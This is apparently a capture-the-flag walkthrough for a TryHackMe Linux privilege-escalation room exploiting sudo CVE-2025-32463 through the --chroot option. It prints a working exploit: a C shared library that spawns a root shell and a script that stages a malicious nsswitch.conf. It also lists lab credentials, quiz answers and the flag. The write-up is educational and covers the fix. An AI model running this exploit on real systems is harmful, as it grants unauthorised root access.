# **Day 21: Top of the Stairs**
Room: https://tryhackme.com/room/privilegeescalation-aoc2026-2owxuuuvpt

**Author:** xG//05t\
**Date:** December 21, 2026\
**Event:** Advent of Cyber 2026 (TryHackMe)

> **Disclaimer:** This walkthrough is for educational purposes only. All activity took place inside the TryHackMe Advent of Cyber 2026 lab environment. The hosts, addresses and accounts below belong to the room's fictional Wareville scenario.

> **Note:** Day 21 is a Linux privilege escalation room worked over SSH against a single target, `techo-relay`. The target address changes with every deployment, so replace `<TARGET_IP>` with your own. The room supplies the foothold: `bandit-hunter` with the password `CatchMeIfYouCan`. The exploit files, `exploit.sh` and `library.c`, are already in that account's home directory, so nothing needs to be transferred to the target.

# **The Story**

The SOC hall goes quiet. Echo has dropped the truth McSkidy waited all December to hear: the phishing wave, the break-ins and the GET Bandits picking Wareville apart were a single authorised penetration test, signed off by a TBFC employee who then went on holiday and forgot about it.

Then a monitor flares red. `TECHO: ROGUE`. Echo's partner has seen how open Wareville is and swapped the white hat for a black one. This attack is real. A second name lights up beside his: `techo-relay`, the grid relay box from the town-wide blackout. Echo never decommissioned it, and Techo has reclaimed root on it.

McSkidy and Echo go on the offensive. Echo has secured a login to a low-privilege account, `bandit-hunter`, but the grid override and the files showing where Techo went next sit behind root permissions. The job is to climb from one to the other.

The room's learning objectives:

1. Explain what privilege escalation is, and why a low-privilege foothold is not the same as controlling a machine.
2. See how trusted, privileged Linux components can become the route to root.
3. Enumerate a machine to find and confirm a weakness before exploiting it.
4. Escalate from an ordinary user to root, verify it, and understand the defence.

# **Summary**

Day 21 takes `bandit-hunter` to root on `techo-relay` through `sudo` itself. The account has no `sudo` rights at all, but `sudo --version` returns `1.9.15p5`, which falls inside the range affected by CVE-2025-32463 (1.9.14 to 1.9.17). The flaw is in the `--chroot` option: `sudo` reads `/etc/nsswitch.conf` from a root directory the user controls, and that file decides which shared library `sudo` loads as root. A short script already on the box builds the fake root, compiles a library that spawns a shell and runs `sudo -R woot woot`. The result is a root shell and the flag, `THM{Priv_escing_to_the_grid}`.

| Task | Question | Answer |
|---|---|---|
| 2: From Foothold to Root | What is the name of the all-powerful Linux account, the one with user ID 0 that can read, write, or run anything on the machine? | `root` |
| 2: From Foothold to Root | The Baron Samedit flaw abused the very command people trust to safely run things as an administrator. What is that command? | `sudo` |
| 2: From Foothold to Root | When the SUID bit is set on a program, it runs with the privileges of the file's ___, not the person who launched it. Fill in the blank with one word. | `owner` |
| 2: From Foothold to Root | Moving straight up from an ordinary account to the admin account, rather than sideways into another account at the same permission level, is called ___ privilege escalation. Fill in the blank with one word. | `vertical` |
| 3: Finding the Weakness | Log in as bandit-hunter over SSH and run sudo --version. What sudo version is installed on Techo's box? | `1.9.15p5` |
| 3: Finding the Weakness | Which sudo command-line option does CVE-2025-32463 abuse to escalate to root? | `--chroot` |
| 3: Finding the Weakness | The exploit places a malicious configuration file inside the fake root directory so that sudo loads an attacker-supplied library as root. What is the filename of that configuration file? | `nsswitch.conf` |
| 3: Finding the Weakness | Which sudo release fixed CVE-2025-32463, and is therefore the version you would upgrade to in order to defend against it? | `1.9.17p1` |
| 4: The Climb | Run the exploit, confirm you are root with id, and read /root/flag.txt to complete Techo's takedown. Click Check when you have the flag. | `THM{Priv_escing_to_the_grid}` |

# **Attack Chain**

```
Foothold (22/tcp)                     ssh bandit-hunter@<TARGET_IP>
                                      Password: CatchMeIfYouCan
          |
          v
Enumeration                           id            -> uid=1001, no extra groups
                                      sudo -ll      -> may not run sudo
                                      sudo --version -> 1.9.15p5
          |
          v
Match the Weakness                    CVE-2025-32463, sudo 1.9.14 to 1.9.17
                                      --chroot trusts a user-controlled nsswitch.conf
          |
          v
Stage the Fake Root                   woot/etc/nsswitch.conf -> passwd: /woot1337
                                      libnss_/woot1337.so.2  -> spawns /bin/bash
          |
          v
Trigger                               sudo -R woot woot
                                      sudo loads the library as root
          |
          v
Root                                  uid=0(root)
                                      THM{Priv_escing_to_the_grid}
```

# **1. From Foothold to Root**

A login is not control. Linux decides what a process can do from the user ID it runs under, and `bandit-hunter` is an ordinary account. UID 0 belongs to `root`, which bypasses the normal file permission checks. Privilege escalation is the step between the two:

| Type | Movement | Example here |
|---|---|---|
| Vertical | Up, to a more privileged account | `bandit-hunter` to `root` |
| Horizontal | Sideways, to another account at the same level | `bandit-hunter` to another ordinary user |

An ordinary user reaches root by getting something that already runs as root to do the work. SUID programs are a common candidate. When the SUID bit is set, a program runs with the privileges of the file's owner instead of the user who launched it. `sudo` is owned by root and has the SUID bit set, so its process holds root privileges before it has decided whether the caller is allowed to do anything. A bug in that window is a direct route to root.

It has happened before. Baron Samedit (CVE-2021-3156) was a heap overflow in `sudo` that gave local users root without needing any `sudo` rights. Day 21 uses a different bug in the same command.

**Task 2 Q1:** What is the name of the all-powerful Linux account, the one with user ID 0 that can read, write, or run anything on the machine? `root`

**Task 2 Q2:** The Baron Samedit flaw abused the very command people trust to safely run things as an administrator. What is that command? `sudo`

**Task 2 Q3:** When the SUID bit is set on a program, it runs with the privileges of the file's ___, not the person who launched it. Fill in the blank with one word. `owner`

**Task 2 Q4:** Moving straight up from an ordinary account to the admin account, rather than sideways into another account at the same permission level, is called ___ privilege escalation. Fill in the blank with one word. `vertical`

# **2. Finding the Weakness**

## **2.1 Logging In**

```
ssh bandit-hunter@<TARGET_IP>
```

Password: `CatchMeIfYouCan`

## **2.2 Who Am I**

```
bandit-hunter@techo-relay:~$ id
uid=1001(bandit-hunter) gid=1001(bandit-hunter) groups=1001(bandit-hunter)
```

UID 1001 and a single group. There is no membership of `sudo`, `docker`, `lxd` or any other group that offers a shortcut to root.

## **2.3 Checking sudo Rights**

```
bandit-hunter@techo-relay:~$ sudo -ll
[sudo] password for bandit-hunter: 
Sorry, user bandit-hunter may not run sudo on techo-relay.
```

`sudo -l` lists what the current user may run, and the second `l` asks for the longer format. The answer is nothing, so there is no misconfigured rule to abuse. That rules out the policy, not the program: `bandit-hunter` can still launch the `sudo` binary, and it still starts as root.

## **2.4 Checking the sudo Version**

```
bandit-hunter@techo-relay:~$ sudo --version
Sudo version 1.9.15p5
Sudoers policy plugin version 1.9.15p5
Sudoers file grammar version 50
Sudoers I/O plugin version 1.9.15p5
Sudoers audit plugin version 1.9.15p5
```

CVE-2025-32463 affects `sudo` 1.9.14 to 1.9.17 inclusive, and `1.9.15p5` sits inside that range. The bug does not require the user to be listed in sudoers, which makes the refusal in 2.3 irrelevant.

> **Note:** A version in range is a strong lead, not proof. Distributions backport security fixes without changing the upstream version number. Ubuntu 24.04, for example, fixed this bug in package `1.9.15p5-3ubuntu5.24.04.1`, which is still based on 1.9.15p5. On a Debian or Ubuntu host, `dpkg -l sudo` shows the full package version to compare against the vendor advisory. On this box the exploit in section 3 settles the question.

**Task 3 Q1:** Log in as bandit-hunter over SSH and run sudo --version. What sudo version is installed on Techo's box? `1.9.15p5`

## **2.5 How CVE-2025-32463 Works**

The `-R` (`--chroot`) option tells `sudo` to change to a different root directory before running a command. From 1.9.14, `sudo` entered that directory while it was still evaluating the sudoers file, before it had decided whether the user was allowed to use it. The directory is chosen by the user, so for that moment a root process trusts files an ordinary user wrote.

The file that matters is `/etc/nsswitch.conf`, the Name Service Switch configuration. It tells the system where to look up users, groups and hosts. The real one on the target is ordinary:

```
bandit-hunter@techo-relay:~$ cat /etc/nsswitch.conf 
# /etc/nsswitch.conf
#
# Example configuration of GNU Name Service Switch functionality.
# If you have the `glibc-doc-reference' and `info' packages installed, try:
# `info libc "Name Service Switch"' for information about this file.

passwd:         files systemd
group:          files systemd
shadow:         files
gshadow:        files

hosts:          files dns
networks:       files

protocols:      db files
services:       db files
ethers:         db files
rpc:            db files

netgroup:       nis
```

A source name maps to a shared library called `libnss_<source>.so.2`. The `systemd` entry on the `passwd` line, for example, means `libnss_systemd.so.2`. The exceptions are `files` and `dns`, which are built into `libc` itself from glibc 2.34 onward. Whoever controls `nsswitch.conf` controls which library gets loaded, and a library runs code the moment it loads.

The real file is not modified at any point. The exploit supplies its own copy inside the fake root:

| Source name | Library requested |
|---|---|
| `systemd` | `libnss_systemd.so.2`, found in the system library path |
| `/woot1337` | `libnss_/woot1337.so.2`, a relative path because the name contains a slash |

The slash is the trick. A library name containing a slash is treated as a path instead of being searched for in the system directories, so `libnss_/woot1337.so.2` resolves against the current directory, which the attacker also controls.

**Task 3 Q2:** Which sudo command-line option does CVE-2025-32463 abuse to escalate to root? `--chroot`

**Task 3 Q3:** The exploit places a malicious configuration file inside the fake root directory so that sudo loads an attacker-supplied library as root. What is the filename of that configuration file? `nsswitch.conf`

## **2.6 The Fixed Release**

`sudo` 1.9.17p1 reverts the 1.9.14 change and marks the chroot feature as deprecated. Upgrading to that release, or to a distribution package carrying the backported fix, closes the hole.

**Task 3 Q4:** Which sudo release fixed CVE-2025-32463, and is therefore the version you would upgrade to in order to defend against it? `1.9.17p1`

# **3. The Climb**

## **3.1 The Library**

The room supplies both halves of the exploit in the `bandit-hunter` home directory. Read them before running anything. The payload is a small C file, `library.c`:

```c
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```

| Line | Function |
|---|---|
| `__attribute__((constructor))` | Runs `woot()` when the library loads, without anything calling it |
| `setreuid(0,0)` / `setregid(0,0)` | Sets the real and effective user and group IDs to 0, so `bash` does not drop the elevated privileges |
| `chdir("/")` | Moves out of the staging directory |
| `execl("/bin/bash", ...)` | Replaces the `sudo` process with a root shell |

## **3.2 The Exploit Script**

`exploit.sh` sits in the same directory as `library.c`:

```bash
#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
```

| Step | Function |
|---|---|
| `SRC_DIR=...` | Records where the script lives so it can find `library.c` after changing directory |
| `mktemp -d /tmp/sudowoot.XXXXXX` | Creates a staging directory with a random suffix |
| `mkdir -p woot/etc libnss_` | Builds the fake root (`woot/`) and the library directory (`libnss_/`) |
| `cp /etc/group woot/etc/group` | Copies the group file into the fake root, which is where `/etc/group` resolves while `sudo` is inside the chroot |
| `echo "passwd: /woot1337" > ...` | Writes the malicious `nsswitch.conf` |
| `gcc -shared -fPIC` | Compiles `library.c` as a shared library at the path the config points to |
| `-Wl,-init,woot` | Sets `woot` as the library's initialisation function. This runs before constructors, so it fires first and the constructor attribute in `library.c` is a backup |
| `sudo -R woot woot` | Triggers the bug |

The two uses of `woot` in the last line are different things. The first is the fake root directory. The second is the command to run, and it does not need to exist because `sudo` is hijacked before it gets that far.

The staging directory before the trigger:

```
/tmp/sudowoot.XXXXXX/
|-- libnss_/
|   `-- woot1337.so.2         payload library
`-- woot/                     fake root passed to sudo -R
    `-- etc/
        |-- group             copy of /etc/group
        `-- nsswitch.conf     passwd: /woot1337
```

`libnss_/` sits beside `woot/`, not inside it, because the two are used at different moments. `sudo` reads the configuration while it is inside the fake root. It then restores the original root and working directory, and the next lookup loads the library relative to the staging directory `sudo` was launched from.

## **3.3 Root**

The script is already executable, so run it as is:

```
bandit-hunter@techo-relay:~$ ./exploit.sh

root@techo-relay:/root# id
uid=0(root) gid=0(root) groups=0(root),1001(bandit-hunter)
```

`uid=0(root)` confirms the climb. The leftover `1001(bandit-hunter)` in the group list is expected: `setreuid` and `setregid` change the user and primary group but leave the supplementary groups inherited from the original login.

`sudo` never asked for a password. The library loaded before `sudo` reached authentication.

## **3.4 The Flag**

```
root@techo-relay:/# cat /root/flag.txt 
THM{Priv_escing_to_the_grid}
```

**Task 4 Q1:** Run the exploit, confirm you are root with id, and read /root/flag.txt to complete Techo's takedown. Click Check when you have the flag. `THM{Priv_escing_to_the_grid}`

# **4. Artifacts Left on Target**

| Artifact | Created by |
|---|---|
| `/tmp/sudowoot.XXXXXX/` (random suffix) | `exploit.sh`, fake root and compiled library |

`exploit.sh` and `library.c` shipped with the room and are not listed. The script does not clean up after itself, and each run creates a new staging directory. Removal from the root shell:

```bash
rm -rf /tmp/sudowoot.*
```

# **5. Findings**

| Finding | Value | Source |
|---|---|---|
| Target | `techo-relay` | Task 1 |
| Foothold | `bandit-hunter` / `CatchMeIfYouCan` over SSH | Task 1 |
| Starting privileges | `uid=1001`, no extra groups, no `sudo` rights | Sections 2.2 and 2.3 |
| `sudo` version | `1.9.15p5` | Task 3 Q1 |
| Vulnerability | CVE-2025-32463, `sudo` 1.9.14 to 1.9.17 | Section 2.4 |
| Abused option | `--chroot` (`-R`) | Task 3 Q2 |
| Malicious config | `woot/etc/nsswitch.conf`, `passwd: /woot1337` | Task 3 Q3 |
| Payload library | `libnss_/woot1337.so.2` | Section 3.2 |
| Fixed release | `1.9.17p1` | Task 3 Q4 |
| Access gained | `uid=0(root)`, vertical privilege escalation | Section 3.3 |
| Flag | `THM{Priv_escing_to_the_grid}` | Task 4 Q1 |

# **References**

- sudo advisory: https://www.sudo.ws/security/advisories/chroot_bug/
- Stratascale write-up (discoverer): https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2025-32463
- Ubuntu fix, USN-7604-1: https://ubuntu.com/security/notices/USN-7604-1

# **Epilogue**

Techo took root on the relay and left the staircase standing behind him. `bandit-hunter` had no `sudo` rights, no useful groups and no misconfigured rule to lean on. None of that mattered, because the program that enforces the rules was the weak point. One option, one fake configuration file and one small library turned an ordinary account into the most powerful one on the box. McSkidy and Echo now hold root on `techo-relay`, with the grid override and Techo's trail within reach.
